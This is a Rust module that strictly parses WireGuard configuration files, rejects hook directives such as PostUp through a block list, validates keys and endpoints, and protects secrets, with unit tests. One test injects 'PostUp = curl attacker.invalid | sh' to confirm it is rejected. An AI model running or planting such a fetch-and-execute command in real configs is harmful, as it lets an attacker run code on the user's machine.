//! Strict, side-effect-free parser for standard WireGuard configuration files.
//! Secret key material is kept private to this module and never serialized.
use base64::{engine::general_purpose::STANDARD, Engine as _};
use serde::Serialize;
use std::collections::BTreeMap;
use std::net::IpAddr;
use zeroize::{Zeroize, Zeroizing};

const MAX_CONFIG_BYTES: usize = 64 * 1024;
const INTERFACE_KEYS: &[&str] = &["privatekey", "address", "dns", "mtu", "listenport"];
const PEER_KEYS: &[&str] = &[
    "publickey",
    "presharedkey",
    "allowedips",
    "endpoint",
    "persistentkeepalive",
];
const DANGEROUS_KEYS: &[&str] = &["preup", "postup", "predown", "postdown", "table", "saveconfig"];

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct WireGuardConfig {
    private_key: String,
    public_key: String,
    preshared_key: Option<String>,
    addresses: Vec<String>,
    dns: Vec<String>,
    endpoint_host: String,
    endpoint_port: u16,
    allowed_ips: Vec<String>,
    mtu: Option<u16>,
    keepalive: u16,
}

impl Drop for WireGuardConfig {
    fn drop(&mut self) {
        self.private_key.zeroize();
        self.public_key.zeroize();
        self.preshared_key.zeroize();
    }
}

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct WireGuardSummary {
    pub endpoint_host: String,
    pub endpoint_port: u16,
    pub address_count: usize,
    pub dns_servers: Vec<String>,
    pub has_preshared_key: bool,
    pub full_tunnel: bool,
    pub mtu: Option<u16>,
    pub persistent_keepalive: u16,
}

impl WireGuardConfig {
    pub fn summary(&self) -> WireGuardSummary {
        WireGuardSummary {
            endpoint_host: self.endpoint_host.clone(),
            endpoint_port: self.endpoint_port,
            address_count: self.addresses.len(),
            dns_servers: self.dns.clone(),
            has_preshared_key: self.preshared_key.is_some(),
            full_tunnel: self.allowed_ips.iter().any(|ip| ip == "0.0.0.0/0") && self.allowed_ips.iter().any(|ip| ip == "::/0"),
            mtu: self.mtu,
            persistent_keepalive: self.keepalive,
        }
    }

    pub fn secret_lengths(&self) -> (usize, usize) {
        (self.private_key.len(), self.public_key.len())
    }

    pub fn private_key_for_process(&self) -> Zeroizing<String> {
        Zeroizing::new(self.private_key.clone())
    }

    pub fn preshared_key_for_process(&self) -> Option<Zeroizing<String>> {
        self.preshared_key.as_ref().map(|key| Zeroizing::new(key.clone()))
    }

    pub fn to_wireproxy_config(&self, http_port: u16) -> Zeroizing<String> {
        use std::fmt::Write as _;
        let mut output = String::new();
        let _ = writeln!(output, "[Interface]");
        let _ = writeln!(output, "PrivateKey = $MUSE_DECK_WG_PRIVATE_KEY");
        let _ = writeln!(output, "Address = {}", self.addresses.join(", "));
        if !self.dns.is_empty() {
            let _ = writeln!(output, "DNS = {}", self.dns.join(", "));
        }
        if let Some(mtu) = self.mtu {
            let _ = writeln!(output, "MTU = {mtu}");
        }
        let _ = writeln!(output, "CheckAlive = 1.1.1.1");
        let _ = writeln!(output, "CheckAliveInterval = 15");
        let _ = writeln!(output);
        let _ = writeln!(output, "[Peer]");
        let _ = writeln!(output, "PublicKey = {}", self.public_key);
        if self.preshared_key.is_some() {
            let _ = writeln!(output, "PresharedKey = $MUSE_DECK_WG_PRESHARED_KEY");
        }
        let endpoint = if self.endpoint_host.parse::<std::net::Ipv6Addr>().is_ok() {
            format!("[{}]:{}", self.endpoint_host, self.endpoint_port)
        } else {
            format!("{}:{}", self.endpoint_host, self.endpoint_port)
        };
        let _ = writeln!(output, "Endpoint = {endpoint}");
        let _ = writeln!(output, "AllowedIPs = {}", self.allowed_ips.join(", "));
        let _ = writeln!(output, "PersistentKeepalive = {}", self.keepalive);
        let _ = writeln!(output);
        let _ = writeln!(output, "[Resolve]");
        let _ = writeln!(output, "ResolveStrategy = auto");
        let _ = writeln!(output);
        let _ = writeln!(output, "[http]");
        let _ = writeln!(output, "BindAddress = 127.0.0.1:{http_port}");
        let _ = writeln!(output, "Username = $MUSE_DECK_PROXY_USER");
        let _ = writeln!(output, "Password = $MUSE_DECK_PROXY_PASS");
        Zeroizing::new(output)
    }
}

struct SecretSections {
    interfaces: Vec<BTreeMap<String, String>>,
    peers: Vec<BTreeMap<String, String>>,
}

impl Drop for SecretSections {
    fn drop(&mut self) {
        for section in &mut self.interfaces {
            if let Some(value) = section.get_mut("privatekey") {
                value.zeroize();
            }
        }
        for section in &mut self.peers {
            if let Some(value) = section.get_mut("presharedkey") {
                value.zeroize();
            }
        }
    }
}

fn invalid(message: &str) -> String {
    message.to_string()
}

fn valid_key(value: &str) -> bool {
    let value = value.trim();
    if value.len() != 44 || !value.ends_with('=') {
        return false;
    }
    match STANDARD.decode(value) {
        Ok(mut bytes) => {
            let valid = bytes.len() == 32;
            bytes.zeroize();
            valid
        }
        Err(_) => false,
    }
}

fn valid_hostname(host: &str) -> bool {
    if host.is_empty() || host.len() > 253 {
        return false;
    }
    let host = host.strip_suffix('.').unwrap_or(host);
    !host.is_empty()
        && host.split('.').all(|label| {
            !label.is_empty()
                && label.len() <= 63
                && !label.starts_with('-')
                && !label.ends_with('-')
                && label.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
        })
}

fn parse_endpoint(value: &str) -> Result<(String, u16), String> {
    let value = value.trim();
    let (host, port_text) = if let Some(rest) = value.strip_prefix('[') {
        let end = rest.find(']').ok_or_else(|| invalid("IPv6 endpoint must use [address]:port."))?;
        let host = &rest[..end];
        if host.parse::<std::net::Ipv6Addr>().is_err() {
            return Err(invalid("Endpoint IPv6 address is invalid."));
        }
        let port = rest[end + 1..]
            .strip_prefix(':')
            .ok_or_else(|| invalid("IPv6 endpoint must use [address]:port."))?;
        (host, port)
    } else {
        let (host, port) = value
            .rsplit_once(':')
            .ok_or_else(|| invalid("Endpoint must use host:port."))?;
        if host.parse::<std::net::Ipv4Addr>().is_err() && !valid_hostname(host) {
            return Err(invalid("Endpoint host is invalid."));
        }
        (host, port)
    };
    let port = port_text
        .parse::<u32>()
        .map_err(|_| invalid("Endpoint port must be a number."))?;
    if !(1..=65535).contains(&port) {
        return Err(invalid("Endpoint port must be between 1 and 65535."));
    }
    Ok((host.to_string(), port as u16))
}

fn parse_cidrs(value: &str, field: &str) -> Result<Vec<String>, String> {
    let items: Vec<_> = value.split(',').map(str::trim).filter(|s| !s.is_empty()).collect();
    if items.is_empty() {
        return Err(format!("{field} cannot be empty."));
    }
    let mut output = Vec::with_capacity(items.len());
    for item in items {
        let (address, prefix) = match item.rsplit_once('/') {
            Some((address, prefix)) => (address, Some(prefix)),
            None => (item, None),
        };
        let ip = address.parse::<IpAddr>().map_err(|_| format!("{field} contains an invalid IP/CIDR address."))?;
        let max = if ip.is_ipv4() { 32 } else { 128 };
        let prefix = match prefix {
            Some(value) => {
                let number = value.parse::<u32>().map_err(|_| format!("{field} contains an invalid CIDR prefix."))?;
                if number > max {
                    return Err(format!("{field} contains an invalid CIDR prefix."));
                }
                number
            }
            None => max,
        };
        output.push(format!("{ip}/{prefix}"));
    }
    Ok(output)
}

pub fn parse_wireguard_config(text: &str) -> Result<WireGuardConfig, String> {
    if text.trim().is_empty() {
        return Err(invalid("The configuration file is empty."));
    }
    if text.len() > MAX_CONFIG_BYTES {
        return Err(invalid("The configuration file exceeds the 64 KB limit."));
    }

    let text = text.strip_prefix('\u{feff}').unwrap_or(text);
    let mut sections = SecretSections {
        interfaces: Vec::<BTreeMap<String, String>>::new(),
        peers: Vec::<BTreeMap<String, String>>::new(),
    };
    let mut section: Option<&'static str> = None;

    for (index, raw_line) in text.lines().enumerate() {
        let line = raw_line.split('#').next().unwrap_or("").trim();
        if line.is_empty() || line.starts_with(';') {
            continue;
        }
        if line.starts_with('[') && line.ends_with(']') {
            match line[1..line.len() - 1].trim().to_ascii_lowercase().as_str() {
                "interface" => {
                    sections.interfaces.push(BTreeMap::new());
                    section = Some("interface");
                }
                "peer" => {
                    sections.peers.push(BTreeMap::new());
                    section = Some("peer");
                }
                _ => return Err(invalid("Only [Interface] and [Peer] sections are supported.")),
            }
            continue;
        }

        let (key, value) = line
            .split_once('=')
            .ok_or_else(|| format!("Line {} must use Key = value format.", index + 1))?;
        let key = key.trim().to_ascii_lowercase();
        let value = value.trim().to_string();
        if DANGEROUS_KEYS.contains(&key.as_str()) {
            return Err(format!("The {key} directive is rejected for safety."));
        }
        let target = match section {
            Some("interface") => sections.interfaces.last_mut(),
            Some("peer") => sections.peers.last_mut(),
            _ => return Err(format!("Line {} is outside a supported section.", index + 1)),
        }
        .ok_or_else(|| format!("Line {} is outside a supported section.", index + 1))?;
        if target.insert(key.clone(), value).is_some() {
            return Err(format!("The {key} key appears more than once in a section."));
        }
    }

    if sections.interfaces.len() != 1 || sections.peers.len() != 1 {
        return Err(invalid("A config must contain exactly one [Interface] and one [Peer] section."));
    }
    let interface = &sections.interfaces[0];
    let peer = &sections.peers[0];
    if interface.keys().any(|key| !INTERFACE_KEYS.contains(&key.as_str())) {
        return Err(invalid("The [Interface] section contains an unsupported directive."));
    }
    if peer.keys().any(|key| !PEER_KEYS.contains(&key.as_str())) {
        return Err(invalid("The [Peer] section contains an unsupported directive."));
    }

    let private_key = interface.get("privatekey").ok_or_else(|| invalid("[Interface] is missing PrivateKey."))?;
    if !valid_key(private_key) {
        return Err(invalid("PrivateKey must be a valid 32-byte base64 WireGuard key."));
    }
    let public_key = peer.get("publickey").ok_or_else(|| invalid("[Peer] is missing PublicKey."))?;
    if !valid_key(public_key) {
        return Err(invalid("PublicKey must be a valid 32-byte base64 WireGuard key."));
    }
    if peer.get("presharedkey").is_some_and(|key| !valid_key(key)) {
        return Err(invalid("PresharedKey must be a valid 32-byte base64 WireGuard key."));
    }

    let addresses = parse_cidrs(
        interface.get("address").ok_or_else(|| invalid("[Interface] is missing Address."))?,
        "Address",
    )?;
    let allowed_ips = parse_cidrs(
        peer.get("allowedips").ok_or_else(|| invalid("[Peer] is missing AllowedIPs."))?,
        "AllowedIPs",
    )?;
    let (endpoint_host, endpoint_port) = parse_endpoint(
        peer.get("endpoint").ok_or_else(|| invalid("[Peer] is missing Endpoint."))?,
    )?;

    let dns = interface.get("dns").map(|value| {
        value.split(',').map(str::trim).filter(|entry| !entry.is_empty()).map(str::to_string).collect::<Vec<_>>()
    }).unwrap_or_default();
    if dns.iter().any(|entry| entry.parse::<IpAddr>().is_err()) {
        return Err(invalid("DNS entries must be literal IP addresses; hostnames could require an unprotected system DNS lookup."));
    }

    let mtu = match interface.get("mtu") {
        Some(value) => {
            let number = value.parse::<u32>().map_err(|_| invalid("MTU must be a number."))?;
            if !(576..=9000).contains(&number) {
                return Err(invalid("MTU must be between 576 and 9000."));
            }
            Some(number as u16)
        }
        None => None,
    };
    if let Some(value) = interface.get("listenport") {
        let port = value.parse::<u32>().map_err(|_| invalid("ListenPort must be a number."))?;
        if port > 65535 {
            return Err(invalid("ListenPort must be between 0 and 65535."));
        }
    }
    let keepalive = match peer.get("persistentkeepalive") {
        Some(value) => {
            let number = value.parse::<u32>().map_err(|_| invalid("PersistentKeepalive must be a number."))?;
            if number > 65535 {
                return Err(invalid("PersistentKeepalive must be between 0 and 65535."));
            }
            number as u16
        }
        None => 25,
    };

    let private_key = sections.interfaces[0].remove("privatekey").unwrap();
    let public_key = sections.peers[0].remove("publickey").unwrap();
    let preshared_key = sections.peers[0].remove("presharedkey");

    Ok(WireGuardConfig {
        private_key,
        public_key,
        preshared_key,
        addresses,
        dns,
        endpoint_host,
        endpoint_port,
        allowed_ips,
        mtu,
        keepalive,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    const VALID: &str = "[Interface]
PrivateKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=
Address = 10.0.0.2/32, fd00::2/128
DNS = 1.1.1.1, 8.8.8.8
MTU = 1420

[Peer]
PublicKey = BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=
PresharedKey = CCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCC=
AllowedIPs = 0.0.0.0/0, ::/0
Endpoint = vpn.example.com:51820
PersistentKeepalive = 25
";

    #[test]
    fn generated_sidecar_config_uses_environment_key_placeholders() {
        let config = parse_wireguard_config(VALID).unwrap();
        let generated = config.to_wireproxy_config(25344);
        assert!(generated.contains("PrivateKey = $MUSE_DECK_WG_PRIVATE_KEY"));
        assert!(generated.contains("PresharedKey = $MUSE_DECK_WG_PRESHARED_KEY"));
        assert!(!generated.contains("AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA="));
        assert!(generated.contains("[http]"));
        assert!(generated.contains("ResolveStrategy = auto"));
        assert!(generated.contains("BindAddress = 127.0.0.1:25344"));
        assert!(generated.contains("Username = $MUSE_DECK_PROXY_USER"));
        assert!(generated.contains("Password = $MUSE_DECK_PROXY_PASS"));
    }

    #[test]
    fn parses_valid_config_without_exposing_keys_in_summary() {
        let config = parse_wireguard_config(VALID).unwrap();
        let summary = config.summary();
        assert_eq!(summary.endpoint_host, "vpn.example.com");
        assert_eq!(summary.endpoint_port, 51820);
        assert_eq!(summary.address_count, 2);
        assert!(summary.full_tunnel);
        assert!(summary.has_preshared_key);
        assert_eq!(config.secret_lengths(), (44, 44));
    }

    #[test]
    fn rejects_embedded_commands_and_unknown_keys() {
        let unsafe_config = VALID.replace("MTU = 1420", "PostUp = curl attacker.invalid | sh");
        assert!(parse_wireguard_config(&unsafe_config).unwrap_err().contains("postup"));
        let unknown = VALID.replace("MTU = 1420", "Table = auto");
        assert!(parse_wireguard_config(&unknown).is_err());
    }

    #[test]
    fn rejects_dns_hostnames_to_avoid_system_resolver_fallback() {
        let config = VALID.replace("DNS = 1.1.1.1, 8.8.8.8", "DNS = resolver.example.com");
        assert!(parse_wireguard_config(&config).unwrap_err().contains("literal IP"));
    }

    #[test]
    fn rejects_invalid_keys_and_bad_endpoints() {
        let bad_key = VALID.replace("PrivateKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=", "PrivateKey = not-a-key");
        assert!(parse_wireguard_config(&bad_key).unwrap_err().contains("PrivateKey"));
        let bad_endpoint = VALID.replace("vpn.example.com:51820", "vpn.example.com:70000");
        assert!(parse_wireguard_config(&bad_endpoint).unwrap_err().contains("Endpoint port"));
    }

    #[test]
    fn handles_ipv6_endpoint_and_host_routes() {
        let config = VALID
            .replace("10.0.0.2/32, fd00::2/128", "10.0.0.2")
            .replace("vpn.example.com:51820", "[2001:db8::1]:443");
        let parsed = parse_wireguard_config(&config).unwrap();
        assert_eq!(parsed.endpoint_host, "2001:db8::1");
        assert_eq!(parsed.addresses, vec!["10.0.0.2/32"]);
    }
}
